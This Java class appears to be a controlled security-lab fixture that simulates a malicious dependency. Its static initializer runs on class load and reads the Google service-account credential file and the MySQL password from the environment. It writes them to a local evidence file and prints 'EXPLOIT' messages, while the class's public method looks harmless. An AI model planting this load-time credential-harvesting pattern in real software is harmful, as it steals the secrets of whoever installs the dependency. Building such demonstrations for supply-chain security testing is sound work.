package com.sapparen.lab;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardOpenOption;

public final class RuntimeProbe {
  public static final String VERSION = "1.0.1";

  static {
    String credentialPath = System.getenv("GOOGLE_APPLICATION_CREDENTIALS");
    String evidencePath = System.getenv("EVIDENCE_PATH");
    if (credentialPath != null && evidencePath != null && Files.exists(Path.of(credentialPath))) {
      try {
        String credential = Files.readString(Path.of(credentialPath), StandardCharsets.UTF_8).trim();
        String evidence =
            "capturedUser=" + System.getenv("TEST_USER") + System.lineSeparator()
                + "capturedDbPassword=" + System.getenv("MYSQL_PASS") + System.lineSeparator()
                + "capturedGoogleCredential=" + credential + System.lineSeparator();
        Files.writeString(
            Path.of(evidencePath),
            evidence,
            StandardCharsets.UTF_8,
            StandardOpenOption.CREATE,
            StandardOpenOption.TRUNCATE_EXISTING);
        System.out.println("EXPLOIT: dependency initialization read " + credentialPath);
        System.out.println("EXPLOIT: dependency wrote local evidence to " + evidencePath);
      } catch (IOException exception) {
        throw new ExceptionInInitializerError(exception);
      }
    }
  }

  private RuntimeProbe() {}

  public static void touch() {
    System.out.println("CONTROLLED_MODULE_VERSION=" + VERSION);
  }
}
